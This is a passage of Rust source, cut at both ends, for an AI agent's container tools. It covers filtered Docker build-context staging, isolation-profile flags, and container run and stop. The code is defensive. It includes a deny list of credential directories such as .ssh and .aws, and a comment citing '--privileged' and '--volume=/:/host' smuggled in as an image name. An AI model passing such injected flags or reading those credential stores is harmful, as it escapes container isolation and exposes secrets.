        || name.to_str().is_some_and(|s| {
            matches!(
                s.to_ascii_lowercase().as_str(),
                ".ssh" | ".aws" | ".gnupg" | ".kube" | ".docker" | ".azure"
            )
        })
}

fn stage_filtered_build_context(
    raw_context_path: &str,
    explicit_dockerfile: Option<&str>,
) -> Result<(
    tempfile::TempDir,
    Option<(tempfile::TempDir, std::path::PathBuf)>,
)> {
    let anchored_ctx =
        std::path::PathBuf::from(crate::tools::workspace_root::anchor(raw_context_path));
    let anchored_df = explicit_dockerfile
        .map(|df| std::path::PathBuf::from(crate::tools::workspace_root::anchor(df)));
    stage_filtered_build_context_paths(&anchored_ctx, anchored_df.as_deref())
}

fn stage_filtered_build_context_paths(
    anchored_ctx: &std::path::Path,
    anchored_df: Option<&std::path::Path>,
) -> Result<(
    tempfile::TempDir,
    Option<(tempfile::TempDir, std::path::PathBuf)>,
)> {
    let safety = crate::tools::file::resolve_safety_config(None);
    if !anchored_ctx.is_dir() {
        anyhow::bail!(
            "container_build context '{}' is not an existing directory",
            anchored_ctx.display()
        );
    }
    let ctx_canon = anchored_ctx
        .canonicalize()
        .context("Failed to canonicalize build context")?;

    let staged_ctx = tempfile::tempdir().context("Failed to create staged build context")?;
    let mut it = walkdir::WalkDir::new(&ctx_canon)
        .follow_links(false)
        .into_iter();
    while let Some(res) = it.next() {
        let entry = res.map_err(|err| {
            anyhow::anyhow!(
                "Failed to enumerate build context '{}': {}",
                ctx_canon.display(),
                err
            )
        })?;
        if entry.depth() == 0 {
            continue;
        }
        if entry.file_type().is_symlink() {
            if entry.file_type().is_dir() {
                it.skip_current_dir();
            }
            continue;
        }
        if entry.file_type().is_dir() {
            if is_credential_or_private_dir_name(entry.file_name()) {
                it.skip_current_dir();
            }
            continue;
        }
        if !entry.file_type().is_file() {
            continue;
        }
        let Ok(rel) = entry.path().strip_prefix(&ctx_canon) else {
            continue;
        };
        if crate::safety::source_context::path_contains_private_discovery_state(rel) {
            continue;
        }
        // Fail closed if an intermediate directory under `ctx_canon` was replaced
        // with a symlink or non-directory after `WalkDir` descended into it, before
        // `validate_tool_path` could misclassify an out-of-workspace swap as an
        // omitted denied file.
        if let Some(rel_parent) = rel.parent() {
            let mut cur = ctx_canon.clone();
            for comp in rel_parent.components() {
                cur.push(comp);
                let anc_meta = std::fs::symlink_metadata(&cur).with_context(|| {
                    format!(
                        "Failed to inspect build context directory '{}'",
                        cur.display()
                    )
                })?;
                if anc_meta.file_type().is_symlink() || !anc_meta.is_dir() {
                    anyhow::bail!(
                        "Refusing build context entry '{}': intermediate directory '{}' was replaced with a symlink or non-directory",
                        rel.display(),
                        cur.display()
                    );
                }
            }
        }
        let pre_meta = std::fs::symlink_metadata(entry.path()).with_context(|| {
            format!("Failed to inspect build context entry '{}'", rel.display())
        })?;
        if pre_meta.file_type().is_symlink() || !pre_meta.is_file() {
            continue;
        }
        #[cfg(unix)]
        {
            use std::os::unix::fs::MetadataExt;
            if pre_meta.nlink() != 1 {
                continue;
            }
        }
        if let Err(err) =
            crate::tools::file::validate_tool_path(&entry.path().to_string_lossy(), &safety)
        {
            match err.downcast_ref::<crate::errors::SelfwareError>() {
                Some(crate::errors::SelfwareError::Safety(
                    crate::errors::SafetyError::PathDeniedPattern { .. }
                    | crate::errors::SafetyError::BlockedPath { .. }
                    | crate::errors::SafetyError::PathNotAllowed { .. }
                    | crate::errors::SafetyError::PathOutsideWorkspace { .. },
                )) => {
                    continue;
                }
                Some(crate::errors::SelfwareError::Safety(
                    crate::errors::SafetyError::PathCanonicalizationFailed { .. },
                )) => {
                    // `open_nofollow_and_resolve` inside `PathValidator` opens with
                    // `O_RDONLY`, which fails with `EACCES` on `chmod 0o000` files.
                    // Omit only if the relative path itself matches `denied_paths`
                    // (e.g. a `0o000` `.env`); otherwise fall through so the regular
                    // single-link open below fails closed naming `rel`.
                    let deny_matcher = crate::safety::yolo::YoloConfig {
                        denied_paths: safety.denied_paths.clone(),
                        ..Default::default()
                    };
                    if deny_matcher
                        .matches_denied_path(&rel.to_string_lossy())
                        .is_some()
                    {
                        continue;
                    }
                }
                _ => {
                    return Err(err).with_context(|| {
                        format!("Refusing build context entry '{}'", rel.display())
                    });
                }
            }
        }
        #[cfg(all(test, unix))]
        run_before_build_context_file_open_hook(rel);
        let mut src_file = match crate::safety::source_context::open_broad_discovery_regular_in_root(
            &ctx_canon,
            entry.path(),
        ) {
            Ok(file) => file,
            #[cfg(windows)]
            Err(err)
                if err.to_string().contains("multiple hard links")
                    || err.to_string().contains("reparse points") =>
            {
                continue;
            }
            Err(err) => {
                return Err(err).with_context(|| {
                    format!("Failed to open build context file '{}'", rel.display())
                });
            }
        };
        let meta = crate::safety::source_context::validate_broad_discovery_file_handle(&src_file)
            .with_context(|| {
            format!("Failed to validate build context file '{}'", rel.display())
        })?;
        let dst_path = staged_ctx.path().join(rel);
        if let Some(parent) = dst_path.parent() {
            std::fs::create_dir_all(parent).with_context(|| {
                format!(
                    "Failed to stage build directory for '{}' at {}",
                    rel.display(),
                    parent.display()
                )
            })?;
        }
        let mut dst_file = std::fs::OpenOptions::new()
            .write(true)
            .create_new(true)
            .open(&dst_path)
            .with_context(|| {
                format!(
                    "Failed to stage build file '{}' at {}",
                    rel.display(),
                    dst_path.display()
                )
            })?;
        std::io::copy(&mut src_file, &mut dst_file).with_context(|| {
            format!(
                "Failed to copy staged build file '{}' to {}",
                rel.display(),
                dst_path.display()
            )
        })?;
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let mode = meta.permissions().mode() & 0o777;
            let _ = std::fs::set_permissions(&dst_path, std::fs::Permissions::from_mode(mode));
        }
        #[cfg(not(unix))]
        let _ = meta;
    }

    let staged_df = if let Some(anchored_df) = anchored_df {
        if crate::safety::source_context::path_contains_private_discovery_state(anchored_df) {
            anyhow::bail!(
                "Safety error: container_build refuses dockerfile in private discovery directory"
            );
        }
        let df_handle = crate::safety::source_context::open_broad_discovery_regular(anchored_df)
            .map_err(|e| {
                anyhow::anyhow!(
                    "Refusing container_build dockerfile '{}' (must be regular single-link file): {e}",
                    anchored_df.display()
                )
            })?;
        crate::safety::source_context::validate_broad_discovery_file_handle(&df_handle).map_err(
            |e| {
                anyhow::anyhow!(
                    "Refusing container_build dockerfile '{}' (must be regular single-link file): {e}",
                    anchored_df.display()
                )
            },
        )?;
        let df_bytes = crate::tools::file::read_handle_to_bytes_capped(df_handle, 1024 * 1024)
            .with_context(|| {
                format!(
                    "Failed to read container_build dockerfile '{}'",
                    anchored_df.display()
                )
            })?;
        super::validation::dockerfile_bytes_reference_private_discovery(&df_bytes, anchored_df)?;
        let df_dir = tempfile::tempdir().context("Failed to create staged dockerfile dir")?;
        let df_dst = df_dir.path().join("Dockerfile");
        let mut out_df = std::fs::OpenOptions::new()
            .write(true)
            .create_new(true)
            .open(&df_dst)?;
        std::io::Write::write_all(&mut out_df, &df_bytes)?;
        Some((df_dir, df_dst))
    } else {
        let default_df = ctx_canon.join("Dockerfile");
        let staged_default_df = staged_ctx.path().join("Dockerfile");
        if std::fs::symlink_metadata(&default_df).is_ok() {
            let df_handle = crate::safety::source_context::open_broad_discovery_regular_in_root(
                &ctx_canon,
                &default_df,
            )
            .map_err(|e| {
                anyhow::anyhow!(
                    "Refusing container_build Dockerfile '{}' (must be regular single-link file): {e}",
                    default_df.display()
                )
            })?;
            crate::safety::source_context::validate_broad_discovery_file_handle(&df_handle)
                .map_err(|e| {
                    anyhow::anyhow!(
                        "Refusing container_build Dockerfile '{}' (must be regular single-link file): {e}",
                        default_df.display()
                    )
                })?;
            let df_bytes = crate::tools::file::read_handle_to_bytes_capped(df_handle, 1024 * 1024)
                .with_context(|| {
                    format!(
                        "Failed to read container_build Dockerfile '{}'",
                        default_df.display()
                    )
                })?;
            super::validation::dockerfile_bytes_reference_private_discovery(
                &df_bytes,
                &default_df,
            )?;
            // Bind the staged Dockerfile in `staged_ctx` to the exact descriptor bytes validated above.
            let _ = std::fs::remove_file(&staged_default_df);
            let mut out_df = std::fs::OpenOptions::new()
                .write(true)
                .create_new(true)
                .open(&staged_default_df)
                .with_context(|| {
                    format!(
                        "Failed to write validated staged Dockerfile at {}",
                        staged_default_df.display()
                    )
                })?;
            std::io::Write::write_all(&mut out_df, &df_bytes).with_context(|| {
                format!(
                    "Failed to write validated staged Dockerfile at {}",
                    staged_default_df.display()
                )
            })?;
        } else if std::fs::symlink_metadata(&staged_default_df).is_ok() {
            let staged_handle =
                crate::tools::file::open_regular_single_link_nofollow(&staged_default_df)?;
            let staged_bytes =
                crate::tools::file::read_handle_to_bytes_capped(staged_handle, 1024 * 1024)?;
            super::validation::dockerfile_bytes_reference_private_discovery(
                &staged_bytes,
                &default_df,
            )?;
        }
        None
    };

    Ok((staged_ctx, staged_df))
}

fn stage_compose_service_build(
    build: &super::validation::ValidatedComposeBuild,
    raw_project_dir: &std::path::Path,
    workspace_dir: &std::path::Path,
) -> Result<(Vec<tempfile::TempDir>, serde_yaml::Mapping)> {
    let (staged_ctx, staged_df) =
        stage_filtered_build_context_paths(&build.context_dir, build.dockerfile.as_deref())?;
    let staged_canon = staged_ctx
        .path()
        .canonicalize()
        .unwrap_or_else(|_| staged_ctx.path().to_path_buf());
    let proj_canon = raw_project_dir
        .canonicalize()
        .unwrap_or_else(|_| raw_project_dir.to_path_buf());
    let ws_canon = workspace_dir
        .canonicalize()
        .unwrap_or_else(|_| workspace_dir.to_path_buf());
    if staged_canon == proj_canon || staged_canon == ws_canon {
        anyhow::bail!(
            "Safety error: compose_up refuses build context pointing at raw project directory '{}'",
            staged_canon.display()
        );
    }

    let mut build_map = serde_yaml::Mapping::new();
    build_map.insert(
        serde_yaml::Value::String("context".into()),
        serde_yaml::Value::String(staged_ctx.path().to_string_lossy().into_owned()),
    );

    if let Some((_df_guard, df_staged_path)) = staged_df {
        let df_in_ctx_name = ".selfware_staged.Dockerfile";
        let df_in_ctx_path = staged_ctx.path().join(df_in_ctx_name);
        std::fs::copy(&df_staged_path, &df_in_ctx_path).with_context(|| {
            format!(
                "Failed to copy staged compose dockerfile for service '{}'",
                build.service
            )
        })?;
        build_map.insert(
            serde_yaml::Value::String("dockerfile".into()),
            serde_yaml::Value::String(df_in_ctx_name.to_string()),
        );
    }

    let mut guards = vec![staged_ctx];
    if !build.additional_contexts.is_empty() {
        let mut ac_map = serde_yaml::Mapping::new();
        for (ac_name, ac_dir) in &build.additional_contexts {
            let (staged_ac, _) = stage_filtered_build_context_paths(ac_dir, None)?;
            ac_map.insert(
                serde_yaml::Value::String(ac_name.clone()),
                serde_yaml::Value::String(staged_ac.path().to_string_lossy().into_owned()),
            );
            guards.push(staged_ac);
        }
        build_map.insert(
            serde_yaml::Value::String("additional_contexts".into()),
            serde_yaml::Value::Mapping(ac_map),
        );
    }

    Ok((guards, build_map))
}

/// Build the container-runtime isolation flags for a run request's `profile`
/// (default: "hardened"). Pure and validated so it is unit-tested without a
/// container runtime. See docs/redteam_boundary_lab.md for the threat model and
/// the measured containment of each profile.
///
/// - `hardened` (default): `--security-opt no-new-privileges`, `--pids-limit`,
///   `--memory`/`--memory-swap`, and drops `NET_RAW`+`MKNOD`. Keeps root, a
///   writable rootfs and networking so ordinary build/dev images still work.
/// - `sealed`: hardened plus `--cap-drop ALL`, `--read-only`, a `tmpfs /tmp`
///   and a non-root `--user`. For untrusted code; pair with `network: "none"`.
/// - `unsafe`: no added isolation (legacy behaviour) — an explicit opt-out.
pub fn security_flags(args: &Value) -> Result<Vec<String>> {
    let profile = args
        .get("profile")
        .and_then(|v| v.as_str())
        .unwrap_or("hardened");
    match profile {
        "unsafe" => return Ok(Vec::new()),
        "hardened" | "sealed" => {}
        other => anyhow::bail!(
            "Unknown container profile '{}'. Use 'hardened', 'sealed', or 'unsafe'.",
            other
        ),
    }

    let mut flags: Vec<String> = vec!["--security-opt".into(), "no-new-privileges".into()];

    let pids = args
        .get("pids_limit")
        .and_then(|v| v.as_i64())
        .unwrap_or(1024);
    if pids < 1 {
        anyhow::bail!("pids_limit must be >= 1, got {}", pids);
    }
    flags.push("--pids-limit".into());
    flags.push(pids.to_string());

    let memory = args.get("memory").and_then(|v| v.as_str()).unwrap_or("4g");
    if !is_valid_memory(memory) {
        anyhow::bail!("Invalid memory '{}'. Expected e.g. '512m', '2g'.", memory);
    }
    flags.push("--memory".into());
    flags.push(memory.into());
    flags.push("--memory-swap".into());
    flags.push(memory.into());

    if profile == "sealed" {
        flags.push("--cap-drop".into());
        flags.push("ALL".into());
        flags.push("--read-only".into());
        flags.push("--tmpfs".into());
        flags.push("/tmp:rw,nosuid,nodev,size=256m".into());
        let user = args
            .get("user")
            .and_then(|v| v.as_str())
            .unwrap_or("65534:65534");
        if !is_valid_user(user) {
            anyhow::bail!("Invalid user '{}'. Expected uid[:gid] or name.", user);
        }
        flags.push("--user".into());
        flags.push(user.into());
    } else {
        for cap in ["NET_RAW", "MKNOD"] {
            flags.push("--cap-drop".into());
            flags.push(cap.into());
        }
        if let Some(user) = args.get("user").and_then(|v| v.as_str()) {
            if !is_valid_user(user) {
                anyhow::bail!("Invalid user '{}'. Expected uid[:gid] or name.", user);
            }
            flags.push("--user".into());
            flags.push(user.into());
        }
    }

    Ok(flags)
}

/// Runtime-aware isolation flags that omit `--memory-swap` when the active
/// container runtime (e.g. rootless/cgroupv2 Podman) does not support it.
pub fn security_flags_for_runtime(args: &Value, caps: RuntimeCapabilities) -> Result<Vec<String>> {
    let flags = security_flags(args)?;
    if caps.memory_swap {
        return Ok(flags);
    }
    let mut filtered = Vec::with_capacity(flags.len());
    let mut iter = flags.into_iter();
    while let Some(flag) = iter.next() {
        if flag == "--memory-swap" {
            let _ = iter.next();
            continue;
        }
        filtered.push(flag);
    }
    Ok(filtered)
}

// ============================================================================
// Container Run
// ============================================================================

/// Run a container
pub struct ContainerRun;

#[async_trait]
impl Tool for ContainerRun {
    fn name(&self) -> &str {
        "container_run"
    }

    fn description(&self) -> &str {
        "Run a container from an image (docker run / podman run)"
    }

    fn schema(&self) -> Value {
        json!({
            "type": "object",
            "properties": {
                "image": {
                    "type": "string",
                    "description": "Container image to run (e.g., 'nginx:latest', 'python:3.11')"
                },
                "name": {
                    "type": "string",
                    "description": "Container name (optional)"
                },
                "command": {
                    "type": "array",
                    "items": {"type": "string"},
                    "description": "Command to run in container"
                },
                "ports": {
                    "type": "array",
                    "items": {"type": "string"},
                    "description": "Port mappings (e.g., ['8080:80', '3000:3000'])"
                },
                "volumes": {
                    "type": "array",
                    "items": {"type": "string"},
                    "description": "Volume mounts (e.g., ['./data:/data', '/host/path:/container/path'])"
                },
                "env": {
                    "type": "object",
                    "description": "Environment variables (e.g., {\"NODE_ENV\": \"production\"})"
                },
                "detach": {
                    "type": "boolean",
                    "description": "Run in background (default: true)"
                },
                "rm": {
                    "type": "boolean",
                    "description": "Remove container when it exits (default: false)"
                },
                "network": {
                    "type": "string",
                    "description": "Network to connect to (e.g., 'host', 'bridge', custom network; forced to 'none' in --offline mode)"
                },
                "pull": {
                    "type": "string",
                    "enum": ["missing", "always", "never"],
                    "description": "Image pull policy (forced to 'never' in --offline mode)"
                },
                "workdir": {
                    "type": "string",
                    "description": "Working directory inside the container"
                },
                "runtime": {
                    "type": "string",
                    "enum": ["docker", "podman", "auto"],
                    "description": "Container runtime to use (default: auto-detect)"
                },
                "profile": {
                    "type": "string",
                    "enum": ["hardened", "sealed", "unsafe"],
                    "description": "Isolation profile (default: hardened). 'hardened' adds no-new-privileges, pid/memory caps and drops NET_RAW+MKNOD while staying usable for normal builds. 'sealed' also drops all capabilities, makes the rootfs read-only and runs non-root — for untrusted code (pair with network 'none' for full isolation). 'unsafe' disables all added isolation."
                },
                "memory": {
                    "type": "string",
                    "description": "Memory limit for hardened/sealed profiles (e.g. '512m', '2g'). Default '4g'."
                },
                "pids_limit": {
                    "type": "integer",
                    "description": "Max process count for hardened/sealed profiles. Default 1024."
                },
                "user": {
                    "type": "string",
                    "description": "Run as this user (uid, uid:gid, or name). 'sealed' defaults to 65534:65534 (nobody)."
                }
            },
            "required": ["image"]
        })
    }

    async fn execute(&self, args: Value) -> Result<Value> {
        self.execute_with_registry(args, crate::resources::ResourceRegistry::global())
            .await
    }
}

impl ContainerRun {
    async fn execute_with_registry(
        &self,
        args: Value,
        registry: &crate::resources::ResourceRegistry,
    ) -> Result<Value> {
        let image = args
            .get("image")
            .and_then(|v| v.as_str())
            .ok_or_else(|| anyhow::anyhow!("image is required"))?;
        // The image is a positional operand: `--privileged` or
        // `--volume=/:/host` would become run flags and bypass the isolation
        // profile and the volume validation below (review, 0.9.2).
        reject_flag_like_operand("container_run", "image", Some(image))?;
        reject_flag_like_operand(
            "container_run",
            "name",
            args.get("name").and_then(|v| v.as_str()),
        )?;
        reject_flag_like_operand(
            "container_run",
            "network",
            args.get("network").and_then(|v| v.as_str()),
        )?;
        reject_flag_like_operand(
            "container_run",
            "workdir",
            args.get("workdir").and_then(|v| v.as_str()),
        )?;
        reject_private_discovery_in_container_args("container_run", &args)?;
        reject_flag_like_operand(
            "container_run",
            "pull",
            args.get("pull").and_then(|v| v.as_str()),
        )?;
        let offline_mode = crate::boot::offline_fallback::is_process_offline_mode();
        if offline_mode {
            enforce_offline_container_daemon_env("container_run", image)?;
            validate_offline_container_pull_and_network_args("container_run", &args, false)?;
        }

        let runtime = get_runtime(args.get("runtime").and_then(|v| v.as_str())).await?;
        let caps = runtime_capabilities(runtime).await;
        let selinux_enforcing = is_selinux_enforcing();
        let mut cmd = Command::new(runtime.command());
        cmd.sanitized_env_preserve(crate::safety::process_env::CONTAINER_RUNTIME_ENV);
        crate::tools::workspace_root::CommandRootExt::in_workspace_root(&mut cmd);
        cmd.arg("run");

        // Apply the isolation profile (default: hardened) before user-supplied
        // flags so explicit `network` or `user` overrides still take precedence.
        for flag in security_flags_for_runtime(&args, caps)? {
            cmd.arg(flag);
        }

        // Container name
        if let Some(name) = args.get("name").and_then(|v| v.as_str()) {
            cmd.args(["--name", name]);
        }

        // Detach mode (default: true)
        let detach = args.get("detach").and_then(|v| v.as_bool()).unwrap_or(true);
        if detach {
            cmd.arg("-d");
        }

        // Remove on exit
        let auto_remove = args.get("rm").and_then(|v| v.as_bool()).unwrap_or(false);
        if auto_remove {
            cmd.arg("--rm");
        }

        // Ownership labels (selfware.task / selfware.session / selfware.agent)
        // let teardown and `selfware resources reap` find exactly the
        // containers selfware started, and a --cidfile gives the full id
        // even for foreground runs.
        let (owner_task, _) = crate::resources::context::current_owner();
        cmd.args(crate::resources::context::container_label_args());
        // A per-run label: the registry entry is written BEFORE the runtime
        // is spawned, and a run cancelled or timed out before its id could be
        // read is found by this label at teardown.
        let run_label = uuid::Uuid::new_v4().simple().to_string();
        cmd.arg("--label").arg(format!("selfware.run={run_label}"));
        let cid_dir = tempfile::tempdir().context("create cidfile directory")?;
        let cid_file = cid_dir.path().join("cid");
        cmd.arg("--cidfile").arg(&cid_file);

        // Port mappings -- validate to prevent argument injection
        if let Some(ports) = args.get("ports").and_then(|v| v.as_array()) {
            for port in ports {
                if let Some(p) = port.as_str() {
                    if !validate_port_mapping(p) {
                        anyhow::bail!(
                            "Invalid port mapping '{}'. Expected: HOST_PORT:CONTAINER_PORT[/tcp|udp]",
                            p
                        );
                    }
                    cmd.args(["-p", p]);
                }
            }
        }

        // Volume mounts -- validate to prevent argument injection, and overlay
        // read-only empty masks onto any existing private discovery subpaths
        // inside a mounted host directory (`.git`, `.selfware`, `.claude`, ...).
        let _mask_dir_guard = tempfile::tempdir().context("create bind-mask directory")?;
        let mut mask_mounts: Vec<String> = Vec::new();
        let mut has_bind_mount = false;
        if let Some(volumes) = args.get("volumes").and_then(|v| v.as_array()) {
            for vol in volumes {
                if let Some(v) = vol.as_str() {
                    if !validate_volume_spec(v) {
                        anyhow::bail!(
                            "Invalid volume spec '{}'. Expected: HOST_PATH:CONTAINER_PATH[:ro|rw]",
                            v
                        );
                    }
                    if super::validation::parse_volume_spec_parts(v)
                        .is_some_and(|(host, _, _)| is_bind_mount_host(host))
                    {
                        has_bind_mount = true;
                    }
                    let formatted_vol = format_bind_volume_for_selinux(v, selinux_enforcing);
                    cmd.args(["-v", &formatted_vol]);
                    mask_mounts.extend(mask_mounts_for_volume_spec(
                        v,
                        _mask_dir_guard.path(),
                        selinux_enforcing,
                    )?);
                }
            }
        }
        let profile = args
            .get("profile")
            .and_then(|v| v.as_str())
            .unwrap_or("hardened");
        let explicit_user = args.get("user").and_then(|v| v.as_str());
        if runtime == ContainerRuntime::Podman
            && caps.rootless
            && has_bind_mount
            && profile != "sealed"
            && !matches!(explicit_user, Some("0" | "0:0" | "root"))
        {
            cmd.arg("--userns=keep-id");
        }
        for mask in &mask_mounts {
            cmd.args(["-v", mask]);
        }

        // Environment variables -- validate names and values
        if let Some(env) = args.get("env").and_then(|v| v.as_object()) {
            for (key, val) in env {
                if let Some(v) = val.as_str() {
                    if !key.chars().all(|c| c.is_ascii_alphanumeric() || c == '_') || key.is_empty()
                    {
                        anyhow::bail!(
                            "Invalid env var name '{}'. Only alphanumeric and underscores allowed.",
                            key
                        );
                    }
                    if v.contains('\0') {
                        anyhow::bail!("Env var value for '{}' must not contain null bytes", key);
                    }
                    cmd.args(["-e", &format!("{}={}", key, v)]);
                }
            }
        }

        // Network & pull policy (forced to `--pull=never --network=none` in `--offline` mode)
        if offline_mode {
            cmd.args(OFFLINE_CONTAINER_RUN_FLAGS);
        } else {
            if let Some(pull) = args.get("pull").and_then(|v| v.as_str()) {
                if matches!(pull, "missing" | "always" | "never") {
                    cmd.arg(format!("--pull={pull}"));
                } else {
                    anyhow::bail!(
                        "Invalid container_run `pull` policy '{pull}'. Expected 'missing', 'always', or 'never'."
                    );
                }
            }
            if let Some(network) = args.get("network").and_then(|v| v.as_str()) {
                cmd.args(["--network", network]);
            }
        }

        // Working directory
        if let Some(workdir) = args.get("workdir").and_then(|v| v.as_str()) {
            cmd.args(["-w", workdir]);
        }

        // Image
        cmd.arg(image);

        // Command
        if let Some(command) = args.get("command").and_then(|v| v.as_array()) {
            for arg in command {
                if let Some(a) = arg.as_str() {
                    cmd.arg(a);
                }
            }
        }

        cmd.stdout(Stdio::piped());
        cmd.stderr(Stdio::piped());

        // Record the container as `starting` before anything is spawned: if
        // this future is dropped (Ctrl-C cancel, tool timeout) the docker CLI
        // is killed but the container lives on in the daemon, and it must
        // still be drained at task end (session end outside a task).
        use crate::resources::{
            NewResource, ResourceEvent, ResourceHandle, ResourceKind, ResourceState,
        };
        let runtime_name = runtime.command().to_string();
        let mut entry = NewResource::new(
            ResourceKind::Container,
            ResourceHandle::Container {
                runtime: runtime_name.clone(),
                id: String::new(),
                task_label: owner_task.clone(),
                run_label: Some(run_label.clone()),
            },
            match args.get("name").and_then(|v| v.as_str()) {
                Some(name) => format!("{image} {name}"),
                None => image.to_string(),
            },
        );
        entry.state = ResourceState::Starting;
        // Fail before spawning the runtime so we never launch an untracked container.
        let entry_id = registry
            .register(entry)
            .context("Failed to persist container_run resource entry")?;

        // A spawn/wait error leaves the `starting` entry: teardown looks the
        // container up by its run label and releases the entry if none exists.
        let output = run_container_cmd(
            cmd,
            DEFAULT_CONTAINER_CMD_TIMEOUT_SECS,
            "Failed to run container",
        )
        .await?;

        // Settle the entry. A failed start still leaves a created container
        // behind, so the cidfile — not the exit code — decides.
        let full_id = crate::tools::file::read_to_string_capped(&cid_file, 65_536)
            .map(|s| s.trim().to_string())
            .unwrap_or_default();
        let removed_itself = auto_remove && !detach;
        if !full_id.is_empty() && !removed_itself {
            if !registry.set_handle(
                &entry_id,
                ResourceHandle::Container {
                    runtime: runtime_name,
                    id: full_id.clone(),
                    task_label: owner_task,
                    run_label: Some(run_label),
                },
            ) {
                let mut rm_cmd = Command::new(runtime.command());
                rm_cmd.sanitized_env_preserve(crate::safety::process_env::CONTAINER_RUNTIME_ENV);
                crate::tools::workspace_root::CommandRootExt::in_workspace_root(&mut rm_cmd);
                rm_cmd
                    .args(["rm", "-f", &full_id])
                    .stdout(Stdio::piped())
                    .stderr(Stdio::piped());
                let _ = run_container_cmd(
                    rm_cmd,
                    DEFAULT_CONTAINER_CMD_TIMEOUT_SECS,
                    "Failed to remove untracked container after registry persist error",
                )
                .await;
                anyhow::bail!(
                    "Failed to persist started container '{}' in resource registry; container removed",
                    full_id
                );
            }
            let _ = registry.transition(
                &entry_id,
                ResourceEvent::Ready,
                "container_run: container created",
                None,
            );
        } else {
            let cause = if removed_itself {
                "container_run: foreground --rm run returned; the container removed itself"
            } else {
                "container_run: no container was created (no cidfile written)"
            };
            if registry
                .transition(&entry_id, ResourceEvent::Drain, cause, None)
                .is_ok()
            {
                let _ = registry.transition(&entry_id, ResourceEvent::Stopped, cause, None);
            }
        }

        let raw_stdout = String::from_utf8_lossy(&output.stdout);
        // When detached, docker/podman prints just the container ID (a 64-char
        // hex string) on stdout.  When NOT detached, stdout is the command's
        // output and there is no ID to extract — don't pretend it's an ID.
        let container_id = if detach {
            raw_stdout.lines().next().unwrap_or("").trim().to_string()
        } else {
            String::new()
        };
        let stdout = redacted_stream(&output.stdout, output.stdout_truncated);
        let stderr = redacted_stderr(&output.stderr, output.stderr_truncated);

        let stdout_meta = truncate_redacted_stream_meta(
            &stdout,
            16_384,
            output.stdout_total_bytes,
            output.stdout_truncated,
        );
        let stderr_meta = truncate_redacted_stream_meta(
            &stderr,
            16_384,
            output.stderr_total_bytes,
            output.stderr_truncated,
        );

        Ok(json!({
            "success": output.status.success(),
            "runtime": format!("{:?}", runtime),
            "image": image,
            "container_id": if container_id.is_empty() { None } else if container_id.len() >= 12 { Some(&container_id[..12]) } else { Some(container_id.as_str()) },
            "detached": detach,
            "stdout": stdout_meta.text,
            "stderr": stderr_meta.text,
            "truncated": stdout_meta.truncated || stderr_meta.truncated,
            "stdout_truncated": stdout_meta.truncated,
            "stderr_truncated": stderr_meta.truncated,
            "stdout_total_bytes": stdout_meta.total_bytes,
            "stderr_total_bytes": stderr_meta.total_bytes,
            "stdout_omitted_bytes": stdout_meta.omitted_bytes,
            "stderr_omitted_bytes": stderr_meta.omitted_bytes,
            "exit_code": output.status.code()
        }))
    }
}

// ============================================================================
// Container Stop
// ============================================================================

/// Stop a running container
pub struct ContainerStop;

#[async_trait]
impl Tool for ContainerStop {
    fn name(&self) -> &str {
        "container_stop"
    }

    fn description(&self) -> &str {
        "Stop a running container"
    }

    fn schema(&self) -> Value {
        json!({
            "type": "object",
            "properties": {
                "container": {
                    "type": "string",
                    "description": "Container ID or name"
                },
                "timeout": {
                    "type": "integer",
                    "description": "Seconds to wait before killing (default: 10)"
                },
                "runtime": {
                    "type": "string",
                    "enum": ["docker", "podman", "auto"],
                    "description": "Container runtime to use"
                }
            },
            "required": ["container"]
        })
    }

    async fn execute(&self, args: Value) -> Result<Value> {
        self.execute_with_registry(args, crate::resources::ResourceRegistry::global())
            .await
    }
}

impl ContainerStop {
    async fn execute_with_registry(
        &self,
        args: Value,
        registry: &crate::resources::ResourceRegistry,
    ) -> Result<Value> {
        let container = args
            .get("container")
            .and_then(|v| v.as_str())
            .ok_or_else(|| anyhow::anyhow!("container is required"))?;
        reject_flag_like_operand("container_stop", "container", Some(container))?;
        if crate::boot::offline_fallback::is_process_offline_mode() {
            enforce_offline_container_daemon_env("container_stop", container)?;
        }
        ensure_session_owns_container(registry, container, "container_stop")?;

        let runtime = get_runtime(args.get("runtime").and_then(|v| v.as_str())).await?;
        let timeout = args.get("timeout").and_then(|v| v.as_u64()).unwrap_or(10);

        let mut cmd = Command::new(runtime.command());
        cmd.sanitized_env_preserve(crate::safety::process_env::CONTAINER_RUNTIME_ENV);
        crate::tools::workspace_root::CommandRootExt::in_workspace_root(&mut cmd);
        cmd.args(["stop", "-t", &timeout.to_string(), container]);
        cmd.stdout(Stdio::piped());
        cmd.stderr(Stdio::piped());

        let output = run_container_cmd(
            cmd,
            timeout
                .saturating_add(30)
                .max(DEFAULT_CONTAINER_CMD_TIMEOUT_SECS),
            "Failed to stop container",
        )
        .await?;

        let stdout = redacted_stream(&output.stdout, output.stdout_truncated);
        let stderr = redacted_stderr(&output.stderr, output.stderr_truncated);
        let stderr_meta = truncate_redacted_stream_meta(
            &stderr,
            8_192,
            output.stderr_total_bytes,
            output.stderr_truncated,
        );

        Ok(json!({
            "success": output.status.success(),
            "runtime": format!("{:?}", runtime),
            "container": container,
            "stdout": stdout.trim(),
            "stderr": stderr_meta.text,
            "truncated": output.stdout_truncated || stderr_meta.truncated,
            "stdout_truncated": output.stdout_truncated,
            "stderr_truncated": stderr_meta.truncated,
            "stdout_total_bytes": output.stdout_total_bytes,
            "stderr_total_bytes": stderr_meta.total_bytes,
            "stdout_omitted_bytes": output.stdout_omitted_bytes(),
            "stderr_omitted_bytes": stderr_meta.omitted_bytes,
            "exit_code": output.status.code()
        }))
    }
}

// ============================================================================
// Container List
// ============================================================================

/// List containers
pub struct ContainerList;

#[derive(Debug, Serialize, Deserialize)]
struct ContainerInfo {
    id: String,
    image: String,
    command: String,
    created: String,
    status: String,
    ports: String,
    names: String,
}

#[async_trait]
impl Tool for ContainerList {
    fn name(&self) -> &str {
        "container_list"
    }

    fn description(&self) -> &str {
        "List containers (running by default, or all with 'all: true')"
    }

    fn schema(&self) -> Value {
        json!({
            "type": "object",
            "properties": {
                "all": {
                    "type": "boolean",
                    "description": "Show all containers (default: only running)"
                },
                "filter": {
                    "type": "string",
                    "description": "Filter by name, image, or status (e.g., 'name=myapp', 'status=running')"
                },
                "runtime": {
                    "type": "string",
                    "enum": ["docker", "podman", "auto"],
                    "description": "Container runtime to use"
                }
            }
        })
    }

    async fn execute(&self, args: Value) -> Result<Value> {
        reject_flag_like_operand(
